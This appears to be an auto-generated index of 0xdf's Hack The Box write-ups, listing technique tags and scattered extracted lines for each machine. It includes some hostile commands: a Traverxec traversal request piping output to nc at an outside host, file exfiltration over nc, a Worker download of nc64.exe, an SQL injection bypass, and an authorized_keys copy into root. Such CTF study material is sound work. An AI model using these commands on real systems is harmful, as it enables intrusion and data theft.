- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/06/21/htb-titanic.html
- Techniques indexées : ubuntu, ffuf, subdomain, flask, feroxbuster, gitea, source-code, docker
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-02-19 13:45 EST`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-02-19 13:58 EST`
  - `, I can exploit the way this behaves. I most recently showed this in my video on CVE-2023-37474 in CopyParty.`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.87 seconds`

## Toby
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/04/16/htb-toby.html
- Techniques indexées : vhosts, wfuzz, wordpress, backdoor, wpscan, gogs, git, source-code
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-10-07 16:07 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-10-07 16:09 EDT`
  - `git clone http://backup.toby.htb/toby-admin/backup.git`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2021-10-09 10:32 UTC`
  - `ProxyChains-3.1 (http://proxychains.sf.net)`
  - `git clone http://backup.toby.htb/toby-admin/personal-webapp.git`
  - `Feeding the hash plus this wordlist into Hashcat breaks it very quickly:`
  - `found two open TCP ports, SSH (22) and HTTP (80):`

## TombWatcher
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/10/11/htb-tombwatcher.html
- Techniques indexées : assume-breach, netexec, netexec-hosts, windows, active-directory, feroxbuster, bloodhound, rusthound-ce
  - `I’ll start the Bloodhound CE docker container, and upload the data.`
  - `over John. From there, Sam can either set John’s password, get a shadow credential, or targeted Kerberoast.`
  - `Looking at the timestamp and the fact that I ran RustHound-CE before BloodHound-Python, it looks like the Python collector missed this entirely.`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-11 18:48 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-11 18:50 UTC`
  - `bloodhound-ce-python`
  - `INFO: BloodHound.py for BloodHound Community Edition`
  - `hashcat alfred.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`

## Toolbox
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/04/27/htb-toolbox.html
- Techniques indexées : windows, wfuzz, docker-toolbox, sqli, injection, postgresql, sqlmap, default-creds
  - `is an older solution for running Docker in Windows, before Windows had native Docker support. It basically ran a VirtualBox Linux VM that runs Docker and its containers.`
  - `SUPPORT_URL="https://blog.docker.com/2016/11/introducing-docker-community-directory-docker-community-slack/"`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-24 13:18 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-23 13:19 EDT`
  - `sqlmap identified the following injection point(s) with a total of 95 HTTP(s) requests:`
  - `Legacy Python is not installed, but Python3 is:`
  - `At the bottom of that page, there’s information on how to SSH into the VM using the username docker and the password tcuser. I considered doing a`
  - `ssh docker@<IP>`

## Topology
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/11/04/htb-topology.html
- Techniques indexées : ubuntu, feroxbuster, ffuf, subdomain, latex, pdftex, file-read, htaccess
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-09-06 17:47 EDT`
  - `hashcat vdaisley.hash`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.94 seconds`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)`

## Traceback
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/08/15/htb-traceback.html
- Techniques indexées : webshell, vim, gobuster, smevk, lua, luvit, ssh, motd
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-03-15 06:35 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-03-15 06:36 EDT`
  - `, and got an SSH connection. In fact, I could have done that through the webshell.`
  - `sudo -u sysadmin /home/sysadmin/luvit privesc.lua`
  - `"cp /home/sysadmin/.ssh/authorized_keys /root/.ssh/"`
  - `These files are going to be run when I SSH into the box. So I’ll immediately SSH into the box as webadmin before the 30 second cleanup happens. When I do, the`
  - `shows the common Linux TCP port combination of SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`

## Travel
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/09/12/htb-travel.html
- Techniques indexées : ubuntu, vhosts, wfuzz, gobuster, wordpress, awesome-rss, simplepie, git
  - `. This is a package that will help generate SSRF Gopher links for all sorts of different services, from mysql to redis to memcache in Python, Ruby, or PHP.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-18 14:06 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-18 14:17 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-18 16:57 EDT`
  - `curl http://blog-dev.travel.htb/.git/HEAD`
  - `curl http://blog-dev.travel.htb/.git/description`
  - `url = git@gitlab.com:0xdf/0xdf.gitlab.io.git`
  - `curl http://blog-dev.travel.htb/.git/config`

## Traverxec
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/04/11/htb-traverxec.html
- Techniques indexées : nostromo, searchsploit, metasploit, htpasswd, hashcat, ssh, john, gtfobins
  - `/opt/john/run/john id_rsa.john`
  - `Loaded 1 password hash (SSH [RSA/DSA/EC/OPENSSH (SSH private keys) 32/64])`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-11-22 07:12 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-11-22 10:27 EST`
  - `curl -s -X POST 'http://<IP>/.%0d./.%0d./.%0d./bin/sh' -d "id | nc <IP> 443"`
  - `backup-ssh-identity-files.tgz | nc <IP> 443`
  - `wget http://david:Nowonly4me@<IP>/~david/protected-file-area/backup-ssh-identity-files.tgz`
  - `/opt/john/run/ssh2john.py home/david/.ssh/id_rsa`

## Trick
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/10/29/htb-trick.html
- Techniques indexées : smtp, smtp-user-enum, zone-transfer, vhosts, wfuzz, feroxbuster, employee-management-system, sqli
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-10-14 20:14 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-10-15 10:29 UTC`
  - `Trying a simple SQL injection auth bypass like a username of “0xdf’ or 1=1;–” works and I am logged in!`
  - `Identify Injection in sqlmap`
  - `sqlmap identified the following injection point(s) with a total of 210 HTTP(s) requests:`
  - `sqlmap identified the following injection point(s) with a total of 137 HTTP(s) requests:`
  - `is a default name for a private key, there’s no reason I can’t just read that SSH key, skipping the LFI remote code execution:`
  - `crackmapexec ssh trick.htb`

## Trickster
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/02/01/htb-trickster.html
- Techniques indexées : subdomain, ffuf, modsecurity, burp, burp-repeater, weppalyzer, git, git-dumper
  - `git clone https://github.com/aelmokhtar/CVE-2024-34716.git`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-09-23 17:08 EDT`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-09-23 18:15 EDT`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-01-28 09:15 EST`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-01-28 09:17 EST`
  - `from ayoubmokhtar.com goes into great detail of how this exploit works, including a link to a POC and a video showing how to turn this XSS into RCE.`
  - `exploit.html exploit.py ps_next_8_theme_malicious.zip README.md requirements.txt reverse_shell.php venv`
  - `file and submitting it as an attachment in the contact form as a PNG. First it has to get the CSRF token and cookie from the page:`

## TwoMillion
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/06/07/htb-twomillion.html
- Techniques indexées : ffuf, feroxbuster, php, ubuntu, javascript, burp, burp-repeater, api
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-06-01 16:59 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-06-01 17:00 EDT`
  - `I’ll need two shells on 2million, which is easy to do with SSH. I’ll unzip the exploit, go into the folder, and run`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for 2million.htb (<IP>)`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.18 seconds`
  - `Nmap scan report for <IP>`

## Unattended
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/08/24/htb-unattended.html
- Techniques indexées : gobuster, sqli, sqlmap, nginx, nginx-aliases, lfi, session-poisoning, socat
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-06-18 02:03 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-06-18 02:04 EDT`
  - `sqlmap resumed the following injection point(s) from stored session:`
  - `I’ve marked in red the included part, which contains the PHPSESSID. If that is set by a cookie, can I set other data there? I’ll add a test cookie:`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.51 seconds`
  - `scans/nmap-scripts <IP>`

## Unbalanced
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/12/05/htb-unbalanced.html
- Techniques indexées : squid, http-proxy, foxyproxy, rsync, encfs, john, gobuster, squidclient
  - `Python3 isn’t installed. Neither is Python. So the PHP webshell works, but the Python reverse shell one liner that it tries to`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-10 20:50 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-10 20:51 EDT`
  - `I’ll add a tunnel to SSH to point at 8080 using SSH control sequences (I could just start a new session as well). I’ll hit enter a couple times, then`
  - `found three open TCP ports, SSH (22), rsync (873), and Squid Proxy (3128):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## UnderPass
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/05/10/htb-underpass.html
- Techniques indexées : snmp, snmpwalk, daloradius, feroxbuster, default-creds, netexec, mosh
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-04 09:35 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-04 09:46 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-04 09:48 UTC`
  - `netexec ssh underpass.htb`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.87 seconds`

## Undetected
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/07/02/htb-undetected.html
- Techniques indexées : feroxbuster, php, wfuzz, vhosts, composer, phpunit, cve-2017-9841, webshell
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-01-28 09:01 EST`
  - `I’ll remove the escape slashes to get the hash in the format Hashcat will accept:`
  - `Using the latest version of Hashcat, it will automatically detect the hash type, but I can also see this is mode 1800 in the`
  - `/opt/hashcat-6.2.5/hashcat.bin steven1_hash /usr/share/wordlists/rockyou.txt`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Unicode
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/05/07/htb-unicode.html
- Techniques indexées : flask, python, jwt-io, feroxbuster, jwt-rsa, open-redirect, filter, waf
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-05 17:49 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-05 17:50 UTC`
  - `“Upload a Threat Report” presents a simple upload form:`
  - `That looks like either a JWT or a Flask cookie. Plugging it into`
  - `(as a JWT is just three base64 encoded string combined with`
  - `on the binary to look for clues about what kind of packager was used to go from Python to an ELF. I’ll notice a lot of strings with`
  - `doesn’t care. I can combine that with the parameter injection to read files with a payload like:`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`

## Union
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/11/22/htb-union.html
- Techniques indexées : uhc, sqli, filter, waf, feroxbuster, burp, burp-repeater, sqli-file
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-11-19 08:29 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-11-19 09:58 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-11-19 16:14 EST`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.64 seconds`
  - `scans/nmap-tcpscripts <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## University
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/08/09/htb-university.html
- Techniques indexées : windows, active-directory, netexec, django, xhtml2pdf, reportlab, cve-2023-33733, container
  - `I’ll start the BloodHound CE Docker container and upload both zip. I’ll mark WAO as owned, but they don’t have any interesting outbound control.`
  - `proxychains netexec ssh <IP>`
  - `Current user: 'wao' was in 'sudo' group, please try '--sudo-check' to check if user can run sudo shell`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-01 18:08 UTC`
  - `A-->D(<a href='#password-spray'>Password Spray</a>);`
  - `I can also approach this using the BloodHound data and DNS. I’ll grab the computers file from the BloodHound zip, and use`
  - `to get access to these internal hosts from my VM. I’ll upload the Windows Chisel binary to University, storing it in`
  - `bloodhound-ce-python`

## Unobtainium
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/09/04/htb-unobtainium.html
- Techniques indexées : kubernetes, deb, package, electron, nodejs, lfi, prototype-pollution, command-injection
  - `token-cleaner-token-wjvf9 kubernetes.io/service-account-token 3 81d`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-08 10:14 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-08 10:24 EDT`
  - `Exploit Command Injection`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2021-04-08 19:03 UTC`
  - `attachdetach-controller-token-5dkkr kubernetes.io/service-account-token 3 81d`
  - `bootstrap-signer-token-xl4lg kubernetes.io/service-account-token 3 81d`
  - `c-admin-token-tfmp2 kubernetes.io/service-account-token 3 81d`

## Unrested
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/03/04/htb-unrested.html
- Techniques indexées : assume-breach, zabbix, burp, burp-repeater, cve-2024-42327, sqli, cve-2024-36467
  - `nmap-protocols, nmap-rpc, nmap-mac-prefixes, and nmap-os-db. If the location of any of these files has`
  - `Nmap obtains some special data at runtime in files named nmap-service-probes, nmap-services,`
  - `nmap.dtd nmap-payloads nmap-service-probes nselib`
  - `nmap-mac-prefixes nmap-protocols nmap-services nse_main.lua`
  - `nmap-os-db nmap-rpc nmap.xsl scripts`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-02-28 14:16 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-02-28 14:17 UTC`
  - `The cookie looks like base64, and it is:`

## UpDown
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/01/21/htb-updown.html
- Techniques indexées : ssrf, feroxbuster, wfuzz, subdomain, git, git-dumper, source-code, php
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-01-14 21:16 UTC`
  - `/opt/git-dumper/git_dumper.py http://siteisup.htb/dev/.git/`
  - `git config --global --add safe.directory /home/oxdf/hackthebox/updown-<IP>/git`
  - `I don’t expect it to reach the first or third one, but I’ll start a Python webserver on mine. When I upload the file, it hangs for a bit, and then returns:`
  - `There’s a really nice method for turning an LFI into RCE using PHP filters. As far as I know, this was first posted`
  - `--rawbase64 RAWBASE64 The base64 value you want to test, the chain will be printed as base64 by PHP, useful to debug.`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`

## Usage
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/08/10/htb-usage.html
- Techniques indexées : ubuntu, ffuf, subdomain, laravel, sqli, sqlmap, blind-sqli, hashcat
  - `I’ll turn on Intercept in Burp, and upload it again. When the request reached my proxy, I’ll find the file upload, and edit it back to`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-12 13:34 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-12 13:35 EDT`
  - `In Burp, I’ll find a legit (no SQL injection) POST to`
  - `sqlmap identified the following injection point(s) with a total of 739 HTTP(s) requests:`
  - `hashcat ./admin.hash rockyou.txt`
  - `The following 4 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`

## Valentine
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/07/28/htb-valentine.html
- Techniques indexées : heartbleed, tmux, dirtycow, oscp-like-v2, oscp-like-v1
  - `Initial nmap shows ssh, http, https, and udp 5353:`
  - `Nmap 7.60 scan initiated Wed Mar 14 09:19:58 2018 as: nmap`
  - `nmap/alludp.nmap`
  - `Nmap 7.60 scan initiated Wed Mar 14 09:20:30 2018 as: nmap`
  - `Starting Nmap 7.60 ( https://nmap.org ) at 2018-03-14 09:23 EDT`
  - `Starting Nmap 7.60 ( https://nmap.org ) at 2018-03-14 09:26 EDT`
  - `Exploit: OpenSSL TLS Heartbeat Extension - 'Heartbleed' Memory Disclosure`
  - `We can use openssl to try to decrypt. It asks for a password… the decode of the base64 collected with heartbleed,`

## Validation
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/09/14/htb-validation.html
- Techniques indexées : uhc, cookies, feroxbuster, burp, burp-repeater, sqli, injection, second-order-sqli
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-13 19:18 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-13 19:21 EDT`
  - `header, and it’s interesting to note that even if I already have a cookie, on changing my username, it sets a new cookie:`
  - `found four open TCP ports, SSH (22), and three HTTP (80, 4566, 8080):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 107.90 seconds`

## Vault
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/04/06/htb-vault.html
- Techniques indexées : gobuster, php, upload, webshell, ssh, credentials, pivot, qemu
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-04 05:18 EST`
  - `will upload, and I know that’s a valid php extension that will likely execute. I’ll save a copy of my simple php webshell:`
  - `While that’s checked, any traffic going through Burp will then proxy through my ssh tunnel.`
  - `Now I’ll start a listener on my ssh session, upload the config, and hit “Test”:`
  - `/var/log/auth.log:Sep 2 15:07:51 DNS sudo: dave : TTY=pts/0 ; PWD=/home/dave ; USER=root ; COMMAND=/usr/bin/nmap <IP> -Pn --source-port=4444 -f`
  - `Starting Nmap 7.01 ( https://nmap.org ) at 2019-03-28 14:05 GMT`
  - `Starting Nmap 7.01 ( https://nmap.org ) at 2019-03-28 14:09 GMT`
  - `Starting Nmap 7.01 ( https://nmap.org ) at 2019-03-28 14:10 GMT`

## Vessel
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/03/25/htb-vessel.html
- Techniques indexées : ffuf, nodejs, express, feroxbuster, git, git-dumper, express-escape-functions, escape-functions
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-03-14 17:22 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-03-14 17:23 EDT`
  - `curl http://vessel.htb/dev/.git/config`
  - `git-dumper http://vessel.htb/dev git`
  - `I can either grab that cookie and put it into Firefox with dev tools, or do it again from the browser and intercept the request with Burp and modify the request.`
  - `just like expected, and then a PHP comment with a base64-encoded blob. I’ll base64 decode to get a serialized PHP object:`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`

## Vintage
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/04/26/htb-vintage.html
- Techniques indexées : assume-breach, active-directory, netexec, evil-winrm, bloodhound, bloodhound-python, bloodhound-ce, kerberos
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-04-19 01:04 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-04-19 01:09 UTC`
  - `bloodhound-ce-python`
  - `INFO: BloodHound.py for BloodHound Community Edition`
  - `start the Bloodhound CE docker container`
  - `~/.local/share/uv/tools/netexec/lib/python3.12/site-packages/nxc`
  - `Targeted Kerberoast the all three SVC_* accounts to get a hash.`
  - `Targeted Kerberoast via bloodyAD / NetExec`

## Visual
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/02/24/htb-visual.html
- Techniques indexées : windows, php, xampp, feroxbuster, visual-studio, csharp, gitea, docker
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-02-20 14:56 EST`
  - `<IP> - - [20/Feb/2024 15:37:42] "GET /test/info/refs?service=git-upload-pack HTTP/1.1" 404 -`
  - `Initialized empty Git repository in /home/oxdf/hackthebox/visual-<IP>/projects/Hello0xdf/.git/`
  - `git remote add origin http://<IP>:3000/0xdf/Hello0xdf.git`
  - `Initialized empty Git repository in /home/oxdf/hackthebox/visual-<IP>/projects/HelloLinux/.git/`
  - `git remote add origin http://<IP>:3000/0xdf/HelloLinux.git`
  - `no changes added to commit (use "git add" and/or "git commit -a")`
  - `Nmap scan report for <IP>`

## Voleur
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/11/01/htb-voleur.html
- Techniques indexées : assume-breach, netexec-hosts, active-directory, windows, netexec-krb5, smbclient-py, smbclient-kerberos, office2john
  - `git clone https://github.com/Fabrizzio53/NetExec.git`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-08 20:48 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-08 20:49 UTC`
  - `python /opt/john/run/office2john.py Access_Review.xlsx |`
  - `hashcat Access_Review.xlsx.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `hashcat svc_winrm.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `A[Access_Review.xlsx]-->B(<a href='#targeted-kerberoast'>Targeted Kerberoast</a>);`

## VulnCicada
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/07/03/htb-vulncicada.html
- Techniques indexées : vulnlab, windows, active-directory, feroxbuster, netexec, nfs, certenroll, adcs
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-16 20:24 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-16 20:26 UTC`
  - `The attacker uses an NTLM relay tool, such as Certipy’s`
  - `certipy relay`
  - `Nmap scan report for <IP>`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.43 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## VulnEscape
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/07/08/htb-vulnescape.html
- Techniques indexées : vulnlab, windows, rdp, netexec, windows-kiosk, kiosk-escape, remote-desktop-plus, perplexity
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-06 19:31 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-06 19:35 UTC`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 15.32 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 12.70 seconds`
  - `netexec rdp <IP>`
  - `SeChangeNotifyPrivilege Bypass traverse checking Enabled`

## Waldo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/12/15/htb-waldo.html
- Techniques indexées : docker, php, ssh, rbash, capabilities
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-08-05 22:08 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-08-05 22:11 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-08-05 22:59 EDT`
  - `Start with nmap, and notice a few things:`
  - `ssh is open, so I should definitely look for keys once I get a shell as a save point (if not an initial access vector).`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Wall
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/12/07/htb-wall.html
- Techniques indexées : gobuster, hydra, centreon, cve-2019-13024, waf, filter, python, uncompyle6
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-09-14 15:02 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-09-14 15:03 EDT`
  - `RCE exploit against Centreon v19.04`
  - `to add the php session cookie to the session and find the token.`
  - `There’s a lot to not like about the way this exploit is written. The payload relies on the insecure`
  - `First, I added a simple upgrade to the payload to get around the WAF, at least for the space, by changing the payload to:`
  - `returns a very typical combination of services, ssh (22) and http (80):`
  - `scans/nmap-alltcp <IP>`

## Watcher
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/10/09/htb-watcher.html
- Techniques indexées : vulnlab, subdomain, ffuf, ubuntu, zabbix, feroxbuster, cve-2024-22120, sqli
  - `CVE-2024-22120-RCE/CVE-2024-22120-RCE.py`
  - `is an SQL injection vulnerability that can leak the admin API token, which can lead to RCE. I showed this exact path on`
  - `CVE-2024-22120-RCE/CVE-2024-22120-LoginAsAdmin.py requests pwntools`
  - `Updated `CVE-2024-22120-RCE/CVE-2024-22120-LoginAsAdmin.py``
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-10-02 20:08 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-10-02 21:18 UTC`
  - `Searching for vulnerabilities in this version of Zabbix turns up several references to CVE-2024-42327, as well as CVE-2024-22116:`
  - `specifically calls out that it can lead to RCE, that 7.0.0alpha1 is vulnerable, and gives the steps to exploit.`

## WhiteRabbit
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/12/13/htb-whiterabbit.html
- Techniques indexées : docker, lft, subdomain, ffuf, gophish, uptime-kuma, n8n, stalwart
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-11-22 18:05 UTC`
  - `, a neat Python-based proxy tool. I’ll create a simple Python script,`
  - `sqlmap identified the following injection point(s) with a total of 601 HTTP(s) requests:`
  - `from the John The Ripper project to make a hash for this archive:`
  - `/opt/john/run/7z2john.pl restic/dev/shm/bob/ssh/bob.7z |`
  - `hashcat bob.7z.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `finds three open TCP ports, SSH (22, 2222) and HTTP (80):`

## Wifinetic
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/09/16/htb-wifinetic.html
- Techniques indexées : openwrt, wpa, reaver, wps, wps-bruteforce, wash
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-09-12 16:18 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-09-12 16:28 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-09-12 16:26 EDT`
  - `crackmapexec ssh <IP>`
  - `finds three open TCP ports, FTP (21), SSH (22) and DNS (53):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.78 seconds`

## WifineticTwo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/07/27/htb-wifinetictwo.html
- Techniques indexées : ubuntu, openplc, c, flask, flask-unsign, cve-2021-31630, c-reverse-shell, wifi
  - `The cookie is three base64-encoded strings, like a JWT or Flask cookie. It’s a Flask cookie:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-13 14:59 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-13 15:02 EDT`
  - `curl <IP>/nmap`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2024-07-21 20:23 UTC`
  - `and upload it to the container using a Python webserver on my VM:`
  - `B-->D(<a href='#add-ssh-key'>Add SSH Key</a>);`
  - `A-->F(<a href='#ssh-with-password'>SSH with password</a>);`

## Worker
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/01/30/htb-worker.html
- Techniques indexées : svn, credentials, password-reuse, vhosts, wfuzz, azure, azure-devops, burp
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-21 10:43 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-21 11:46 EDT`
  - `Upload Webshell`
  - `I first tried to just upload a file by picking one of the repos (in this case alpha) clicking the Upload file(s) button:`
  - `It pops a form where I can select a basic ASPX webshell, but I got an error that I can’t upload in the master branch:`
  - `Now I can select Upload file(s) again, and this time my upload (from`
  - `I’ll start a local Python webserver and then upload`
  - `powershell -c wget <IP>/nc64.exe -outfile \programdata\nc.exe`

## Writer
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/12/11/htb-writer.html
- Techniques indexées : feroxbuster, sqli, injection, auth-bypass, ffuf, sqlmap, burp, burp-repeater
  - `uid=1001(john) gid=1001(john) groups=1001(john),1003(management)`
